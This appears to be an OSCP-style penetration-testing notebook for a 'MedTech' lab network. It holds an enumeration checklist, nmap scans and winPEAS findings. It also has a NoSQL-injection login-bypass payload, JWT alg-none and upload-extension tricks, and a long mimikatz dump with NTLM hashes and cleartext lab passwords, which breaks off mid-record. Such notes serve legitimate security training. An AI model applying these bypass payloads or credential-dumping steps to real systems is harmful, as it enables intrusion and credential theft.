
**Use Machine Name, username, password, directory, hosts etc
## 🏠 **Local Info**
- [ ] **Local IP**:
  ```r
192.168.45.184
  ```

---

## 🧭 **Target Information**
- [ ] **IP Address**
```bash
172.16.199.10
```
```
Challenge1 - VM 1 OS Credentials:

```
No credentials were provided for this machine
```

172.16.199.11
```
```

Challenge1 - VM 2 OS Credentials:

```
No credentials were provided for this machine
```

192.168.199.120
```
```
Challenge1 - VM 3 OS Credentials:

```
No credentials were provided for this machine
```

192.168.199.121
```
```
Challenge1 - VM 4 OS Credentials:

```
No credentials were provided for this machine
```

192.168.199.122

```
```
Challenge1 - VM 5 OS Credentials:

```
No credentials were provided for this machine
```
172.16.199.12
```
```
Challenge1 - VM 6 OS Credentials:

```
No credentials were provided for this machine
```
172.16.199.13
```
```
Challenge1 - VM 7 OS Credentials:

```
No credentials were provided for this machine
```

172.16.199.14
```
```
Challenge1 - VM 8 OS Credentials:

```
No credentials were provided for this machine
```

172.16.199.82
```
```
Challenge1 - VM 9 OS Credentials:

```
No credentials were provided for this machine
```

172.16.199.83
```
```
Challenge1 - VM 10 OS Credentials:
```
- [ ] **Hostname**: 
- [ ] **OS**: 
- [ ] **Date**: 

---

## 🔍 **Nmap Scans**
- [ ] **Full Scan**:
  ```bash
  
  ```

---

## 📌 **Open Ports**
- [ ] **Fill open ports**:

| Port | Service | Version | Notes |
|------|---------|---------|-------|
|      |         |         |       |

---

# 🎯 **Service Enumeration**

## 📂 **FTP (21)**
- [ ] **Anonymous Login** checked
- [ ] **Banner captured**
- [ ] **Notes added**
- [ ] **Commands tried**

---

## 🔐 **SSH (22)**
- [ ] **Banner captured**
- [ ] **Notes added**
- [ ] **Credentials tried**

---

# 🌐 **HTTP/HTTPS (80, 443, 8080, etc.)**

## 1️⃣ **Initial Access**
- [ ] Access over **HTTP/HTTPS**
- [ ] Check **standard and non-standard ports**
- [ ] **Observe redirections**

---

## 2️⃣ **Page Source & JavaScript**
- [ ] **View page source**
  - [ ] Check for **HTML comments**, **credentials**
  - [ ] Identify **JavaScript** files
- [ ] **Analyze JavaScript**
  - [ ] Deobfuscate if needed
  - [ ] Extract **endpoints/secrets**
- [ ] Identify **backend tech** (PHP, Flask, Node.js, etc.)

---

## 3️⃣ **HTTP Headers**
- [ ] Use `curl`:
  ```bash
  curl -I http(s)://<target>
  ```
- [ ] Review Headers:
  - [ ] **Server**
  - [ ] **X-Powered-By**
  - [ ] **Set-Cookie**
  - [ ] **Location**
  - [ ] **Custom headers/leaks**

---

## 4️⃣ **Technology Fingerprinting**
- [ ] **Wappalyzer**
- [ ] **BuiltWith**
- [ ] **whatweb**
- [ ] Identify:
  - [ ] **Web Server**
  - [ ] **Backend Language**
  - [ ] **CMS/Platform**
  - [ ] **JS Libraries**

---

## 5️⃣ **Application Language Detection**
- [ ] Confirm **backend language**
- [ ] Adjust **bruteforce strategy**

---

## 6️⃣ **Manual Browsing**
- [ ] Click **every link, button, page**
- [ ] Watch **DevTools** for **XHR/hidden content**

---

## 7️⃣ **Burp Suite**
- [ ] Intercept **all traffic**
- [ ] Test **different HTTP verbs** (GET, POST, PUT, HEAD)

---

## 8️⃣ **Execution After Redirect (EAR)**
- [ ] Capture **redirections**
- [ ] Check for **sensitive data** loading **before** redirect

---

## 9️⃣ **robots.txt & sitemap.xml**
- [ ] Check:
  ```bash
  curl http://<target>/robots.txt
  curl http://<target>/sitemap.xml
  ```

---

## 🔟 **Sensitive File Discovery**
- [ ] Check common files:
  - [ ] `/phpinfo.php`
  - [ ] `/config.php`
  - [ ] `.env`
  - [ ] `.git/config`
  - [ ] `.htaccess`
- [ ] Run directory bruteforce:
  ```bash
  gobuster dir -u http://<target> -w wordlist.txt
  ffuf -u http://<target>/FUZZ -w wordlist.txt
  ```

---

## 1️⃣1️⃣ **Version Disclosure**
- [ ] Check:
  - [ ] `/version`
  - [ ] `/info.php`
  - [ ] `/readme.html`
- [ ] Look for **version leaks** in **headers/assets**

---

## 1️⃣2️⃣ **Form and Input Handling**
- [ ] Test **form inputs**
- [ ] Test **JS validation bypass**
- [ ] Test **file uploads**:
  - [ ] `.php`
  - [ ] `.jpg.php`
  - [ ] `.pHp`
- [ ] Check **upload directory execution**

---

## 1️⃣3️⃣ **API Enumeration**
- [ ] Search for **API endpoints** in **JavaScript**
- [ ] Check for **Swagger**, **/graphql**
- [ ] Test APIs with **Postman/Burp**

---

## 1️⃣4️⃣ **Authentication Testing**
- [ ] Try **default credentials**
- [ ] Test bypasses:
  - [ ] **NoSQL Injection**:
    ```json
    {"user": "admin", "pass": {"$ne": null}}
    ```
  - [ ] **JWT tampering** (alg set to `none`)
  - [ ] **Password reset flaws**

---

## 1️⃣5️⃣ **Functionality Enumeration**
- [ ] Explore **application logic**
- [ ] Test **different user/session states**

---

## 1️⃣6️⃣ **Input Fuzzing**
- [ ] Fuzz with:
  - [ ] **Large payloads**
  - [ ] **Null/empty input**
  - [ ] **Special/unicode characters**
- [ ] Observe:
  - [ ] **Status codes**
  - [ ] **Response size**
  - [ ] **Processing times**

---

## 1️⃣7️⃣ **Tools Checklist**
- [ ] `curl`
- [ ] `Burp Suite`
- [ ] `Postman`
- [ ] `gobuster` / `ffuf` / `feroxbuster`
- [ ] `Wappalyzer` / `BuiltWith` / `whatweb`
- [ ] `wpscan` (WordPress)
- [ ] `droopescan` (Drupal)
- [ ] `nuclei`

---

> 🧠 **Tip:** Combine **passive** (headers, page source) + **active** (fuzzing, upload testing, brute-forcing) for **maximum surface coverage**.

---

# 📡 **Other Services**

---

## 🖥️ **SMB (139/445)**
- [ ] List **Shares**
- [ ] Access **Shares**
- [ ] Enum commands:
  ```bash
  smbclient -L //<IP> -N
  enum4linux -a <IP>
  smbmap -H <IP>
  ```

---

## 🛢️ **MySQL (3306)**
- [ ] Capture **Version**
- [ ] Attempt **Authentication**


---

# 📚 **Loot Collection**

- [ ] **Usernames**:
  ```bash
Administrator            
Guest                    
joe                      
krbtgt                   
leon                     
mario                    
offsec                   
peach                    
wario                    
yoshi
```
```
goomba [8e9e1516818ce4e54247e71e71b5f436]
wario  [fdf36048c1cf88f5630381c5e38feb8e]
toad   [5be63a865b65349851c1f11a067a3068]
daisy  [abf36048c1cf88f5603381c5128feb8e]
```


- [ ] **Passwords**:
  ```bash
  
  ```

- [ ] **Downloaded Files**:


---

# 📋 **Next Steps**
- [ ] 
- [ ] 
- [ ] 

---

## 🔍 **Nmap Scans**  **192.168.199.121**
- [ ] **Full Scan**:
  ```bash
 Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-22 18:24 BST
Nmap scan report for 192.168.199.121
Host is up (0.027s latency).
Not shown: 65521 closed tcp ports (reset)
PORT      STATE SERVICE       VERSION
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: MedTech
|_http-server-header: Microsoft-IIS/10.0
| http-methods: 
|_  Potentially risky methods: TRACE
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49668/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
49670/tcp open  msrpc         Microsoft Windows RPC
49671/tcp open  msrpc         Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2025-07-22T17:25:58
|_  start_date: N/A
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 71.34 seconds


  ```


## 🔍 **Nmap Scans**  **192.168.199.120**
- [ ] **Full Scan**:
  ```bash
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-22 18:24 BST
Nmap scan report for 192.168.199.120
Host is up (0.027s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u1 (protocol 2.0)
| ssh-hostkey: 
|   3072 84:72:7e:4c:bb:ff:86:ae:b0:03:00:79:a1:c5:af:34 (RSA)
|   256 f1:31:e5:75:31:36:a2:59:f3:12:1b:58:b4:bb:dc:0f (ECDSA)
|_  256 5a:05:9c:fc:2f:7b:7e:0b:81:a6:20:48:5a:1d:82:7e (ED25519)
80/tcp open  http    WEBrick httpd 1.6.1 (Ruby 2.7.4 (2021-07-07))
|_http-title: PAW! (PWK Awesome Website)
|_http-server-header: WEBrick/1.6.1 (Ruby/2.7.4/2021-07-07)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 14.36 seconds

  ```


## 🔍 **Nmap Scans**  **192.168.199.122**
- [ ] **Full Scan**:
  ```bash
└─# nmap -p- --min-rate 10000 -sCV 192.168.199.122
Starting Nmap 7.95 ( https://nmap.org ) at 2025-07-22 18:26 BST
Nmap scan report for 192.168.199.122
Host is up (0.027s latency).
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE  VERSION
22/tcp   open  ssh      OpenSSH 8.9p1 Ubuntu 3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 60:f9:e1:44:6a:40:bc:90:e0:3f:1d:d8:86:bc:a9:3d (ECDSA)
|_  256 24:97:84:f2:58:53:7b:a3:f7:40:e9:ad:3d:12:1e:c7 (ED25519)
1194/tcp open  openvpn?
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 15.08 seconds
  ```

### Usernames

```
robart brown
robart.brown
robert
brown
r.brown
```

### Passwords

```

```


----
### Inside AD

```
Administrator            beccy                    daniela                  
Guest                    john                     krbtgt                   
marcus                   
```

### Winpeas 96 Actionables

- [ ] C:\Users\apache.ERA : apache [Allow: AllAccess]
- [ ] Apache Server(Apache Software Foundation - Apache Server)["C:\xampp\apache\bin\httpd.exe" -k runservice]
- [ ] MySQL(MySQL)[C:\xampp\mysql\bin\mysqld.exe MySQL] - Autoload - No quotes and Space detected
- [ ] **C:\Program Files\Microsoft SQL Server\150\Setup Bootstrap\Log\20221003_103430\ConfigurationFile.ini**
- [ ] C:\Program Files\Microsoft SQL Server\90\Shared\SqlWriterConfig.ini
- [ ] 

### 121 Mimikatz
```
mimikatz # Privilege '20' OK
 
sekurlsa::logonpasswords
mimikatz # 
Authentication Id : 0 ; 334002 (00000000:000518b2)
Session           : Interactive from 1
User Name         : joe
Domain            : MEDTECH
Logon Server      : DC01
Logon Time        : 4/17/2024 12:28:59 PM
SID               : S-1-5-21-976142013-3766213998-138799841-1106
        msv :
         [00000003] Primary
         * Username : joe
         * Domain   : MEDTECH
         * NTLM     : 08d7a47a6f9f66b97b1bae4178747494
         * SHA1     : a0c2285bfad20cc614e2d361d6246579843557cd
         * DPAPI    : 58de53296298ce0f98087ae902c88735
        tspkg :
        wdigest :
         * Username : joe
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : joe
         * Domain   : MEDTECH.COM
         * Password : (null)
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 283779 (00000000:00045483)
Session           : Service from 0
User Name         : joe
Domain            : MEDTECH
Logon Server      : DC01
Logon Time        : 4/17/2024 12:28:56 PM
SID               : S-1-5-21-976142013-3766213998-138799841-1106
        msv :
         [00000003] Primary
         * Username : joe
         * Domain   : MEDTECH
         * NTLM     : 08d7a47a6f9f66b97b1bae4178747494
         * SHA1     : a0c2285bfad20cc614e2d361d6246579843557cd
         * DPAPI    : 58de53296298ce0f98087ae902c88735
        tspkg :
        wdigest :
         * Username : joe
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : joe
         * Domain   : MEDTECH.COM
         * Password : Flowers1
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 283777 (00000000:00045481)
Session           : Service from 0
User Name         : joe
Domain            : MEDTECH
Logon Server      : DC01
Logon Time        : 4/17/2024 12:28:56 PM
SID               : S-1-5-21-976142013-3766213998-138799841-1106
        msv :
         [00000003] Primary
         * Username : joe
         * Domain   : MEDTECH
         * NTLM     : 08d7a47a6f9f66b97b1bae4178747494
         * SHA1     : a0c2285bfad20cc614e2d361d6246579843557cd
         * DPAPI    : 58de53296298ce0f98087ae902c88735
        tspkg :
        wdigest :
         * Username : joe
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : joe
         * Domain   : MEDTECH.COM
         * Password : Flowers1
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 125373 (00000000:0001e9bd)
Session           : Service from 0
User Name         : MSSQL$SQLEXPRESS
Domain            : NT Service
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:44 PM
SID               : S-1-5-80-3880006512-4290199581-1648723128-3569869737-3631323133
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : 95eb897dd6e14226286a544fe5a131d5
         * SHA1     : fb64454756c6379067715db6dbc97384818a6776
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : WEB02$
         * Domain   : MEDTECH.COM
         * Password : (null)
        ssp :
        credman :
         [00000000]
         * Username : hacked
         * Domain   : localhost
         * Password : P@ssw0rd!
        cloudap :

Authentication Id : 0 ; 996 (00000000:000003e4)
Session           : Service from 0
User Name         : WEB02$
Domain            : MEDTECH
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:43 PM
SID               : S-1-5-20
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : 95eb897dd6e14226286a544fe5a131d5
         * SHA1     : fb64454756c6379067715db6dbc97384818a6776
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : web02$
         * Domain   : MEDTECH.COM
         * Password : 09 10 b5 1b 10 b9 46 19 39 30 d6 81 4b 5d 34 5f 22 82 70 23 af 78 ca b5 fe 71 35 74 be ac ce e9 d7 84 16 f4 cf 7c e5 b0 0a b8 b5 18 51 d1 ab 00 cd 41 88 92 c7 c1 48 ab 57 ef d8 3c 86 d9 bb 82 3b a8 14 72 d5 3d 4a ce b6 54 ec af 26 d3 6c b1 39 49 b8 69 91 96 92 70 3e 06 cb 47 fb 3c 8b da 66 b8 93 0c 4e 33 60 13 9d 0c dd 14 0b 06 6f 0a df 6c 37 9c df 90 f4 cb 25 f7 10 6b a4 28 98 3e c7 29 a2 20 6c fe e4 cd ca b4 d0 09 0a 01 78 12 c7 47 b1 5e c4 3c ec 63 a6 79 44 fd f1 c4 95 9c 66 70 15 c7 2c 34 a0 48 23 b5 01 fa c2 40 96 42 0b 19 6b bf 7f 84 c8 11 a9 a6 99 71 b6 41 85 ad 54 3b 3f e3 45 6a 44 f4 d0 b2 5f 54 24 f0 b0 9a 88 85 75 28 7c 47 af 30 37 56 2c ff a5 df 91 b7 72 1c 7a 89 14 c6 15 d3 cf 4e 65 1d 94 2d fe 96 
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 47649 (00000000:0000ba21)
Session           : Interactive from 1
User Name         : UMFD-1
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:43 PM
SID               : S-1-5-96-0-1
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : 95eb897dd6e14226286a544fe5a131d5
         * SHA1     : fb64454756c6379067715db6dbc97384818a6776
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : WEB02$
         * Domain   : medtech.com
         * Password : 09 10 b5 1b 10 b9 46 19 39 30 d6 81 4b 5d 34 5f 22 82 70 23 af 78 ca b5 fe 71 35 74 be ac ce e9 d7 84 16 f4 cf 7c e5 b0 0a b8 b5 18 51 d1 ab 00 cd 41 88 92 c7 c1 48 ab 57 ef d8 3c 86 d9 bb 82 3b a8 14 72 d5 3d 4a ce b6 54 ec af 26 d3 6c b1 39 49 b8 69 91 96 92 70 3e 06 cb 47 fb 3c 8b da 66 b8 93 0c 4e 33 60 13 9d 0c dd 14 0b 06 6f 0a df 6c 37 9c df 90 f4 cb 25 f7 10 6b a4 28 98 3e c7 29 a2 20 6c fe e4 cd ca b4 d0 09 0a 01 78 12 c7 47 b1 5e c4 3c ec 63 a6 79 44 fd f1 c4 95 9c 66 70 15 c7 2c 34 a0 48 23 b5 01 fa c2 40 96 42 0b 19 6b bf 7f 84 c8 11 a9 a6 99 71 b6 41 85 ad 54 3b 3f e3 45 6a 44 f4 d0 b2 5f 54 24 f0 b0 9a 88 85 75 28 7c 47 af 30 37 56 2c ff a5 df 91 b7 72 1c 7a 89 14 c6 15 d3 cf 4e 65 1d 94 2d fe 96 
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 1069401 (00000000:00105159)
Session           : Service from 0
User Name         : DefaultAppPool
Domain            : IIS APPPOOL
Logon Server      : (null)
Logon Time        : 7/23/2025 12:20:49 PM
SID               : S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : 95eb897dd6e14226286a544fe5a131d5
         * SHA1     : fb64454756c6379067715db6dbc97384818a6776
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : WEB02$
         * Domain   : medtech.com
         * Password : 09 10 b5 1b 10 b9 46 19 39 30 d6 81 4b 5d 34 5f 22 82 70 23 af 78 ca b5 fe 71 35 74 be ac ce e9 d7 84 16 f4 cf 7c e5 b0 0a b8 b5 18 51 d1 ab 00 cd 41 88 92 c7 c1 48 ab 57 ef d8 3c 86 d9 bb 82 3b a8 14 72 d5 3d 4a ce b6 54 ec af 26 d3 6c b1 39 49 b8 69 91 96 92 70 3e 06 cb 47 fb 3c 8b da 66 b8 93 0c 4e 33 60 13 9d 0c dd 14 0b 06 6f 0a df 6c 37 9c df 90 f4 cb 25 f7 10 6b a4 28 98 3e c7 29 a2 20 6c fe e4 cd ca b4 d0 09 0a 01 78 12 c7 47 b1 5e c4 3c ec 63 a6 79 44 fd f1 c4 95 9c 66 70 15 c7 2c 34 a0 48 23 b5 01 fa c2 40 96 42 0b 19 6b bf 7f 84 c8 11 a9 a6 99 71 b6 41 85 ad 54 3b 3f e3 45 6a 44 f4 d0 b2 5f 54 24 f0 b0 9a 88 85 75 28 7c 47 af 30 37 56 2c ff a5 df 91 b7 72 1c 7a 89 14 c6 15 d3 cf 4e 65 1d 94 2d fe 96 
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 771207 (00000000:000bc487)
Session           : Batch from 0
User Name         : Administrator
Domain            : WEB02
Logon Server      : WEB02
Logon Time        : 4/17/2024 12:31:31 PM
SID               : S-1-5-21-1364059446-3280107051-2039649012-500
        msv :
         [00000003] Primary
         * Username : Administrator
         * Domain   : WEB02
         * NTLM     : b2c03054c306ac8fc5f9d188710b0168
         * SHA1     : 14260fbb8c532d874a11696bcb3ee176120c0875
        tspkg :
        wdigest :
         * Username : Administrator
         * Domain   : WEB02
         * Password : (null)
        kerberos :
         * Username : Administrator
         * Domain   : WEB02
         * Password : (null)
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 669352 (00000000:000a36a8)
Session           : Service from 0
User Name         : MSSQL$MICROSOFT##WID
Domain            : NT SERVICE
Logon Server      : (null)
Logon Time        : 4/17/2024 12:30:58 PM
SID               : S-1-5-80-1184457765-4068085190-3456807688-2200952327-3769537534
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : 95eb897dd6e14226286a544fe5a131d5
         * SHA1     : fb64454756c6379067715db6dbc97384818a6776
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : WEB02$
         * Domain   : medtech.com
         * Password : 09 10 b5 1b 10 b9 46 19 39 30 d6 81 4b 5d 34 5f 22 82 70 23 af 78 ca b5 fe 71 35 74 be ac ce e9 d7 84 16 f4 cf 7c e5 b0 0a b8 b5 18 51 d1 ab 00 cd 41 88 92 c7 c1 48 ab 57 ef d8 3c 86 d9 bb 82 3b a8 14 72 d5 3d 4a ce b6 54 ec af 26 d3 6c b1 39 49 b8 69 91 96 92 70 3e 06 cb 47 fb 3c 8b da 66 b8 93 0c 4e 33 60 13 9d 0c dd 14 0b 06 6f 0a df 6c 37 9c df 90 f4 cb 25 f7 10 6b a4 28 98 3e c7 29 a2 20 6c fe e4 cd ca b4 d0 09 0a 01 78 12 c7 47 b1 5e c4 3c ec 63 a6 79 44 fd f1 c4 95 9c 66 70 15 c7 2c 34 a0 48 23 b5 01 fa c2 40 96 42 0b 19 6b bf 7f 84 c8 11 a9 a6 99 71 b6 41 85 ad 54 3b 3f e3 45 6a 44 f4 d0 b2 5f 54 24 f0 b0 9a 88 85 75 28 7c 47 af 30 37 56 2c ff a5 df 91 b7 72 1c 7a 89 14 c6 15 d3 cf 4e 65 1d 94 2d fe 96 
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 995 (00000000:000003e3)
Session           : Service from 0
User Name         : IUSR
Domain            : NT AUTHORITY
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:44 PM
SID               : S-1-5-17
        msv :
        tspkg :
        wdigest :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        kerberos :
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 126878 (00000000:0001ef9e)
Session           : Service from 0
User Name         : SQLTELEMETRY$SQLEXPRESS
Domain            : NT Service
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:44 PM
SID               : S-1-5-80-1985561900-798682989-2213159822-1904180398-3434236965
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : 95eb897dd6e14226286a544fe5a131d5
         * SHA1     : fb64454756c6379067715db6dbc97384818a6776
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : WEB02$
         * Domain   : medtech.com
         * Password : 09 10 b5 1b 10 b9 46 19 39 30 d6 81 4b 5d 34 5f 22 82 70 23 af 78 ca b5 fe 71 35 74 be ac ce e9 d7 84 16 f4 cf 7c e5 b0 0a b8 b5 18 51 d1 ab 00 cd 41 88 92 c7 c1 48 ab 57 ef d8 3c 86 d9 bb 82 3b a8 14 72 d5 3d 4a ce b6 54 ec af 26 d3 6c b1 39 49 b8 69 91 96 92 70 3e 06 cb 47 fb 3c 8b da 66 b8 93 0c 4e 33 60 13 9d 0c dd 14 0b 06 6f 0a df 6c 37 9c df 90 f4 cb 25 f7 10 6b a4 28 98 3e c7 29 a2 20 6c fe e4 cd ca b4 d0 09 0a 01 78 12 c7 47 b1 5e c4 3c ec 63 a6 79 44 fd f1 c4 95 9c 66 70 15 c7 2c 34 a0 48 23 b5 01 fa c2 40 96 42 0b 19 6b bf 7f 84 c8 11 a9 a6 99 71 b6 41 85 ad 54 3b 3f e3 45 6a 44 f4 d0 b2 5f 54 24 f0 b0 9a 88 85 75 28 7c 47 af 30 37 56 2c ff a5 df 91 b7 72 1c 7a 89 14 c6 15 d3 cf 4e 65 1d 94 2d fe 96 
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 997 (00000000:000003e5)
Session           : Service from 0
User Name         : LOCAL SERVICE
Domain            : NT AUTHORITY
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:43 PM
SID               : S-1-5-19
        msv :
        tspkg :
        wdigest :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        kerberos :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 78521 (00000000:000132b9)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:43 PM
SID               : S-1-5-90-0-1
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : b6191454048eb6ea7bb3058ed8c088f2
         * SHA1     : b6813ae6c2316b049456dc02ce0122bd62438a5c
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : WEB02$
         * Domain   : medtech.com
         * Password : ad 90 b4 19 89 a2 4d a1 d8 76 a9 cd 8c 3c 0d e8 ed 94 3d f6 80 2d 1c 6c af 70 65 28 20 75 29 6c 35 dd ae 7f 24 67 f3 c3 1e b2 c8 39 f4 35 a4 8c 39 3a 5b 3f 4f 86 6c 36 34 df f7 d5 4f ba 8c 5d 96 56 10 20 a2 46 69 70 3b 17 73 e9 d0 6f 18 b4 db 31 6d 88 f6 be ca 4b 8b a8 4e b9 b9 b9 05 6e b7 5f be 69 58 63 58 bb 3f 1a 86 33 ec cb 74 da 05 c5 31 aa 26 bf cd 51 7e a4 2c 44 f7 18 eb 16 ba 36 db 3d d3 89 36 46 04 c7 a7 9e f7 bc 28 5a 7c 99 f3 8a da c1 6b af bb ef ea a5 71 30 1a 3d 35 6b eb 44 da d4 58 7b b9 59 4b 42 7b f1 93 7b 04 92 f3 30 9e 12 f8 fe ec fd 8b f5 ca 06 a7 ce f6 6f 85 80 33 dc 92 95 1b 6d ca 5d ea df 7b 86 50 a6 f1 e1 92 4e d4 5c 2f f0 e9 f1 71 79 eb 56 64 2a ca 05 89 aa d3 25 84 1f 17 d1 57 ab 0b 16 
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 78503 (00000000:000132a7)
Session           : Interactive from 1
User Name         : DWM-1
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:43 PM
SID               : S-1-5-90-0-1
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : 95eb897dd6e14226286a544fe5a131d5
         * SHA1     : fb64454756c6379067715db6dbc97384818a6776
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : WEB02$
         * Domain   : medtech.com
         * Password : 09 10 b5 1b 10 b9 46 19 39 30 d6 81 4b 5d 34 5f 22 82 70 23 af 78 ca b5 fe 71 35 74 be ac ce e9 d7 84 16 f4 cf 7c e5 b0 0a b8 b5 18 51 d1 ab 00 cd 41 88 92 c7 c1 48 ab 57 ef d8 3c 86 d9 bb 82 3b a8 14 72 d5 3d 4a ce b6 54 ec af 26 d3 6c b1 39 49 b8 69 91 96 92 70 3e 06 cb 47 fb 3c 8b da 66 b8 93 0c 4e 33 60 13 9d 0c dd 14 0b 06 6f 0a df 6c 37 9c df 90 f4 cb 25 f7 10 6b a4 28 98 3e c7 29 a2 20 6c fe e4 cd ca b4 d0 09 0a 01 78 12 c7 47 b1 5e c4 3c ec 63 a6 79 44 fd f1 c4 95 9c 66 70 15 c7 2c 34 a0 48 23 b5 01 fa c2 40 96 42 0b 19 6b bf 7f 84 c8 11 a9 a6 99 71 b6 41 85 ad 54 3b 3f e3 45 6a 44 f4 d0 b2 5f 54 24 f0 b0 9a 88 85 75 28 7c 47 af 30 37 56 2c ff a5 df 91 b7 72 1c 7a 89 14 c6 15 d3 cf 4e 65 1d 94 2d fe 96 
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 47664 (00000000:0000ba30)
Session           : Interactive from 0
User Name         : UMFD-0
Domain            : Font Driver Host
Logon Server      : (null)
Logon Time        : 4/17/2024 12:28:43 PM
SID               : S-1-5-96-0-0
        msv :
         [00000003] Primary
         * Username : WEB02$
         * Domain   : MEDTECH
         * NTLM     : 95eb897dd6e14226286a544fe5a131d5
         * SHA1     : fb64454756c6379067715db6dbc97384818a6776
        tspkg :
        wdigest :
         * Username : WEB02$
         * Domain   : MEDTECH
         * Password : (null)
        kerberos :
         * Username : WEB02$
         * Domain   : medtech.com
         * Password : 09 10 b5 1b 10 b9 46 19 39 30 d6 81 4b 5d 34 5f 22 82 70 23 af 78 ca b5 fe 71 35 74 be ac ce e9 d7 84 16 f4 cf 7c e5 b0 0a b8 b5 18 51 d1 ab 00 cd 41 88 92 c7 c1 48 ab 57 ef d8 3c 86 d9 bb 82 3b a8 14 72 d5 3d 4a ce b6 54 ec af 26 d3 6c b1 39 49 b8 69 91 96 92 70 3e 06 cb 47 fb 3c 8b da 66 b8 93 0c 4e 33 60 13 9d 0c dd 14 0b 06 6f 0a df 6c 37 9c df 90 f4 cb 25 f7 10 6b a4 28 98 3e c7 29 a2 20 6c fe e4 cd ca b4 d0 09 0a 01 78 12 c7 47 b1 5e c4 3c ec 63 a6 79 44 fd f1 c4 95 9c 66 70 15 c7 2c 34 a0 48 23 b5 01 fa c2 40 96 42 0b 19 6b bf 7f 84 c8 11 a9 a6 99 71 b6 41 85 ad 54 3b 3f e3 45 6a 44 f4 d0 b2 5f 54 24 f0 b0 9a 88 85 75 28 7c 47 af 30 37 56 2c ff a5 df 91 b7 72 1c 7a 89 14 c6 15 d3 cf 4e 65 1d 94 2d fe 96 
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 46391 (00000000:0000b537)
